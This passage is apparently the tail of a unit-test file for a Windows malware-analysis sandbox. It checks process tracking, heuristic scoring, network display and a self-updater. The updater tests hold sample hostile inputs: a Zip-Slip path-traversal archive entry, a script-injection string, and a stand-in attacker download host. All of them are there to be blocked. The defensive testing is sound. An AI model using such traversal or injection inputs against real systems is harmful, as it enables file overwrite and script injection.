    def test_v151_native_wevt_rstrtmgr_shared_read_and_gui_dpi(self) -> None:
        """Native Win32 shared-read, DNS cache query, RestartManager, wevtapi subscriber, and Sandbox Cloak."""
        from PyQt5.QtWidgets import QApplication
        from voidbox.core.wevt_native import WevtPullSubscription
        from voidbox.core.win32_native import (
            find_locking_pids_rstrtmgr,
            read_shared_file_bytes,
            resolve_cached_dns_ips,
        )
        from voidbox.gui.main_window import VoidBoxMainWindow

        with tempfile.TemporaryDirectory() as td:
            f = Path(td) / "Кирилиця & Тест.bin"
            payload = b"MZ\x90\x00VOIDBOX_SHARED_READ_OK"
            with open(f, "wb") as fh:
                fh.write(payload)
                fh.flush()
                data = read_shared_file_bytes(str(f), max_bytes=1024)
            self.assertEqual(data, payload)
            pids = find_locking_pids_rstrtmgr(str(f))
            self.assertIsInstance(pids, list)

        ips = resolve_cached_dns_ips("localhost")
        self.assertIsInstance(ips, list)

        sub = WevtPullSubscription("Application", "*[System[(EventID=999999)]]")
        try:
            _ = sub.open()
            _ = sub.drain_xml_events(max_events=4)
        finally:
            sub.close()

        from voidbox.core.controller import AnalysisController
        app = QApplication.instance() or QApplication([])
        win = VoidBoxMainWindow(AnalysisController())
        try:
            self.assertTrue(win.act_sandbox_cloak.isCheckable())
            self.assertTrue(win.act_sandbox_cloak.isChecked())
            self.assertTrue(hasattr(win, "_refresh_dpi_table_metrics"))
            win._refresh_dpi_table_metrics()
        finally:
            win.close()
            app.processEvents()

    def test_v153_signed_browser_no_fp_and_wireshark_network_and_pro_tabs(self) -> None:
        """Signed browser cache writes stay Score 0; Wireshark Network stitches SNI; Pro tabs toggle cleanly."""
        from PyQt5.QtWidgets import QApplication
        from voidbox.core.controller import AnalysisController
        from voidbox.core.event_bus import EventBus
        from voidbox.core.heuristics import HeuristicEngine
        from voidbox.core.models import (
            EventCategory,
            NetworkConnInfo,
            Severity,
            TargetMetadata,
            TargetMode,
            TelemetryEvent,
        )
        from voidbox.gui.main_window import VoidBoxMainWindow

        bus = EventBus()
        eng = HeuristicEngine(bus)
        meta = TargetMetadata(
            mode=TargetMode.FILE,
            display_name="msedge.exe",
            path=r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            pe_info={
                "is_pe": True,
                "machine": "x64",
                "has_authenticode_sig": True,
                "packed_warning": False,
                "max_entropy": 6.4,
                "anti_vm_indicators": [],
                "suspicious_apis": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"],
            },
        )
        eng.evaluate_metadata(meta)
        eng.evaluate_event(
            TelemetryEvent(
                event_id=1,
                timestamp_iso="2026-12-04T00:00:01Z",
                elapsed_ms=50.0,
                category=EventCategory.MEMORY,
                severity=Severity.HIGH,
                action="YARA_MATCH",
                target=meta.path,
                summary="YARA generic API cluster",
                details={"rule_name": "VoidBox_Process_Injection_APIs", "severity": "HIGH", "source_type": "file"},
            )
        )
        for i in range(20):
            p = rf"C:\Users\WDAGUtilityAccount\AppData\Local\Temp\scoped_dir1234\CRX_INSTALL\chunk_{i}.js"
            eng.evaluate_event(
                TelemetryEvent(
                    event_id=10 + i,
                    timestamp_iso="2026-12-04T00:00:02Z",
                    elapsed_ms=100.0 + i * 5.0,
                    category=EventCategory.FILE,
                    severity=Severity.INFO,
                    action="FILE_CREATED",
                    target=p,
                    summary="Created browser extension chunk",
                    details={"path": p},
                )
            )
        self.assertEqual(eng.get_score(), 0)

        app = QApplication.instance() or QApplication([])
        win = VoidBoxMainWindow(AnalysisController())
        try:
            # Verify Simple/Pro preset switching
            win._apply_tab_preset(pro=False)
            vis_simple = [
                win.telemetry_tabs.tabText(i)
                for i in range(win.telemetry_tabs.count())
                if win.telemetry_tabs.isTabVisible(i)
            ]
            self.assertEqual(vis_simple, ["Timeline", "Behavior Map", "Processes", "Network"])

            win._apply_tab_preset(pro=True)
            vis_pro = [
                i for i in range(win.telemetry_tabs.count()) if win.telemetry_tabs.isTabVisible(i)
            ]
            self.assertEqual(len(vis_pro), 8)
            win._apply_tab_preset(pro=False)

            # Verify Wireshark-style Network stream enriches TCP connection with TLS SNI hostname
            conns = [
                NetworkConnInfo(
                    key="100:TCP:10.0.0.2:50000->92.123.189.99:443",
                    pid=100,
                    process_name="msedge.exe",
                    protocol="TCP",
                    local_ip="10.0.0.2",
                    local_port=50000,
                    remote_ip="92.123.189.99",
                    remote_port=443,
                    domain="",
                    state="ESTABLISHED",
                    first_seen_ms=120.0,
                )
            ]
            sni = [{"protocol": "TLS", "sni": "www.bing.com", "remote_ip": "92.123.189.99", "remote_port": 443}]
            win._sync_network_stream(conns, [], sni, [])
            self.assertEqual(win._net_stack.currentIndex(), 1)
            self.assertEqual(win.connections_table.rowCount(), 2)
            self.assertEqual(win.connections_table.item(0, 5).text(), "www.bing.com")
        finally:
            win.close()
            app.processEvents()

    def test_v154_pid_reuse_does_not_adopt_os_tree(self) -> None:
        """PID reuse of exited smss.exe PID (e.g. 912) must NEVER adopt csrss/wininit/lsass/svchost."""
        from unittest.mock import patch
        from voidbox.core.event_bus import EventBus
        from voidbox.monitors.process_monitor import ProcessMonitor, is_critical_os_process

        self.assertTrue(is_critical_os_process(4, "System", ""))
        self.assertTrue(is_critical_os_process(924, "csrss.exe", r"C:\Windows\System32\csrss.exe"))
        self.assertTrue(is_critical_os_process(988, "wininit.exe", r"C:\Windows\System32\wininit.exe"))
        self.assertTrue(is_critical_os_process(1004, "lsass.exe", r"C:\Windows\System32\lsass.exe"))
        self.assertTrue(is_critical_os_process(2000, "vmcomputeagent.exe", ""))
        self.assertFalse(is_critical_os_process(9999, "payload.exe", r"C:\Temp\payload.exe"))

        class _DummyJob:
            def __init__(self) -> None:
                self.assigned: list[int] = []

            def assign_pid(self, pid: int) -> bool:
                self.assigned.append(pid)
                return True

            def poll_completion(self, timeout_ms: int = 0):
                return None

            def post_stop_sentinel(self) -> None:
                pass

        class _FakeProc:
            def __init__(self, info: dict) -> None:
                self.info = info

            def cpu_percent(self, interval=None) -> float:
                return 0.0

        now = time.time()
        boot_time = now - 600.0
        bus = EventBus()
        job = _DummyJob()
        mon = ProcessMonitor(bus, job)  # type: ignore[arg-type]
        mon._session_start_epoch = now - 1.0
        # Malware spawned R8.exe which Windows gave recycled PID 912 (formerly smss.exe)
        mon._record_new_process(
            912,
            ppid_hint=5000,
            name_hint="R8.exe",
            exe_hint=r"C:\ProgramData\Microsoft\Intel\R8.exe",
            create_time_hint=now,
        )

        fake_procs = [
            _FakeProc({"pid": 912, "ppid": 5000, "name": "R8.exe", "exe": r"C:\ProgramData\R8.exe", "cmdline": ["R8.exe"], "create_time": now}),
            # Boot-time OS processes whose PPID was the old smss.exe (912)
            _FakeProc({"pid": 924, "ppid": 912, "name": "csrss.exe", "exe": r"C:\Windows\System32\csrss.exe", "cmdline": [], "create_time": boot_time}),
            _FakeProc({"pid": 988, "ppid": 912, "name": "wininit.exe", "exe": r"C:\Windows\System32\wininit.exe", "cmdline": [], "create_time": boot_time}),
            _FakeProc({"pid": 1000, "ppid": 988, "name": "services.exe", "exe": r"C:\Windows\System32\services.exe", "cmdline": [], "create_time": boot_time + 1.0}),
            _FakeProc({"pid": 1004, "ppid": 988, "name": "lsass.exe", "exe": r"C:\Windows\System32\lsass.exe", "cmdline": [], "create_time": boot_time + 1.0}),
            # Even a non-critical older service born before the session must NOT be adopted
            _FakeProc({"pid": 1008, "ppid": 912, "name": "helper_old.exe", "exe": r"C:\Windows\System32\helper_old.exe", "cmdline": [], "create_time": boot_time + 2.0}),
            # A process with AccessDenied (create_time=None) must fail-closed
            _FakeProc({"pid": 1012, "ppid": 912, "name": "protected_ppl.exe", "exe": "", "cmdline": [], "create_time": None}),
            # Genuine child spawned by R8.exe AFTER R8.exe started MUST be adopted
            _FakeProc({"pid": 9999, "ppid": 912, "name": "miner_stage2.exe", "exe": r"C:\Temp\miner_stage2.exe", "cmdline": ["miner_stage2.exe"], "create_time": now + 0.5}),
        ]

        fake_basic = {p.info["pid"]: (p.info["ppid"], p.info["name"]) for p in fake_procs}
        fake_children: dict[int, list[int]] = {}
        for p in fake_procs:
            fake_children.setdefault(p.info["ppid"], []).append(p.info["pid"])
        fake_by_pid = {p.info["pid"]: p.info for p in fake_procs}

        def _fake_query(pid: int):
            info = fake_by_pid.get(pid)
            if not info:
                return 0, "", "", "", None
            cmd = " ".join(info.get("cmdline") or [])
            return info["ppid"], info["name"], info["exe"], cmd, info["create_time"]

        with patch(
            "voidbox.monitors.process_monitor._snapshot_processes_fast",
            return_value=(fake_basic, fake_children),
        ), patch(
            "voidbox.monitors.process_monitor._safe_query_psutil_proc",
            side_effect=_fake_query,
        ):
            mon._sweep_processes()

        tracked = mon.get_tracked_pids()
        self.assertIn(912, tracked)
        self.assertIn(9999, tracked)
        for forbidden in (924, 988, 1000, 1004, 1008, 1012):
            self.assertNotIn(forbidden, tracked)
            self.assertNotIn(forbidden, job.assigned)

    def test_v160_self_updater_security_and_winter_submenu(self) -> None:
        """Self-updater validates HTTPS GitHub hosts, SHA256SUMS, Zip-Slip, helper script, and Winter submenu."""
        import zipfile
        from unittest.mock import patch
        from PyQt5.QtWidgets import QApplication
        from voidbox.core.update_checker import (
            build_update_helper_script,
            is_trusted_github_url,
            parse_sha256sums,
            safe_extract_zip,
        )
        from voidbox.gui.main_window import VoidBoxMainWindow, _markdown_to_themed_html

        # 0. Rich Text Markdown renderer for update dialog (escapes XSS & renders nested bold+code)
        rich_html = _markdown_to_themed_html(
            "## [1.6.0] - 2026-12-04\n### Added\n- **One-Click (`Update Now`)**: verified `SHA256SUMS.txt`\n<script>alert(1)</script>\n",
            "full_dark",
        )
        self.assertIn("<h3", rich_html)
        self.assertIn("<h4", rich_html)
        self.assertIn("<b>One-Click (<code", rich_html)
        self.assertNotIn("**", rich_html)
        self.assertIn("<ul ", rich_html)
        self.assertNotIn("<script>", rich_html)
        self.assertIn("&lt;script&gt;", rich_html)

        # 1. Trusted host allowlist
        self.assertTrue(is_trusted_github_url("https://github.com/ParityLock/VoidBox/releases/download/v1.6.0/VoidBox-v1.6.0-windows-x64.zip"))
        self.assertTrue(is_trusted_github_url("https://objects.githubusercontent.com/github-production-release-asset/123"))
        self.assertFalse(is_trusted_github_url("http://github.com/ParityLock/VoidBox/releases/download/v1.6.0/a.zip"))
        self.assertFalse(is_trusted_github_url("https://evil.example.com/VoidBox.zip"))

        # 2. SHA256SUMS parser
        sample_sums = (
            "a" * 64 + "  VoidBox-v1.6.0-windows-x64.zip\n"
            + "b" * 64 + "  VoidBox.exe\n"
        )
        parsed = parse_sha256sums(sample_sums)
        self.assertEqual(parsed["voidbox-v1.6.0-windows-x64.zip"], "a" * 64)
        self.assertEqual(parsed["voidbox.exe"], "b" * 64)

        # 3. Safe ZIP extraction + Zip-Slip block
        good_zip = self.tmp_path / "good.zip"
        with zipfile.ZipFile(good_zip, "w") as zf:
            zf.writestr("VoidBox.exe", b"MZtest")
        out_dir = self.tmp_path / "stage_good"
        safe_extract_zip(good_zip, out_dir)
        self.assertTrue((out_dir / "VoidBox.exe").is_file())

        bad_zip = self.tmp_path / "zipslip.zip"
        with zipfile.ZipFile(bad_zip, "w") as zf:
            zf.writestr("../../escaped.txt", b"nope")
        with self.assertRaises(ValueError):
            safe_extract_zip(bad_zip, self.tmp_path / "stage_bad")

        # 4. Helper batch script generation
        work_root = self.tmp_path / "upd_work"
        work_root.mkdir(parents=True, exist_ok=True)
        bat = build_update_helper_script(
            staging_dir=out_dir,
            target_dir=self.tmp_path / "app_dir",
            work_root=work_root,
            current_pid=12345,
            relaunch_cmd=[str(self.tmp_path / "app_dir" / "VoidBox.exe")],
        )
        bat_txt = bat.read_text(encoding="utf-8")
        self.assertIn("set PID=12345", bat_txt)
        self.assertIn("/XD Samples Reports", bat_txt)
        self.assertIn("Sandbox_Runner.wsb", bat_txt)
        self.assertIn("VoidBox.exe", bat_txt)

        # 5. Settings -> Themes -> Winter submenu structure & calm background default
        app = QApplication.instance() or QApplication([])
        ctrl = AnalysisController()
        with patch("voidbox.gui.vt_widget._load_ui_settings", return_value={}):
            win = VoidBoxMainWindow(ctrl)
            try:
                winter_actions = [a.text() for a in win._winter_menu.actions() if a.text()]
                self.assertIn("Winter Snowfall", winter_actions)
                self.assertIn("Faster Snow", winter_actions)
                self.assertIn("Mouse Wind", winter_actions)
                self.assertIn("Accumulate on UI", winter_actions)
                self.assertIn("Accumulate on All Controls", winter_actions)
                self.assertIn("RMB Black Hole", winter_actions)
                self.assertFalse(win.act_snow_accumulate.isChecked())
                self.assertFalse(win.act_snow_all_controls.isEnabled())
            finally:
                win.close()
                app.processEvents()


if __name__ == "__main__":
    unittest.main()
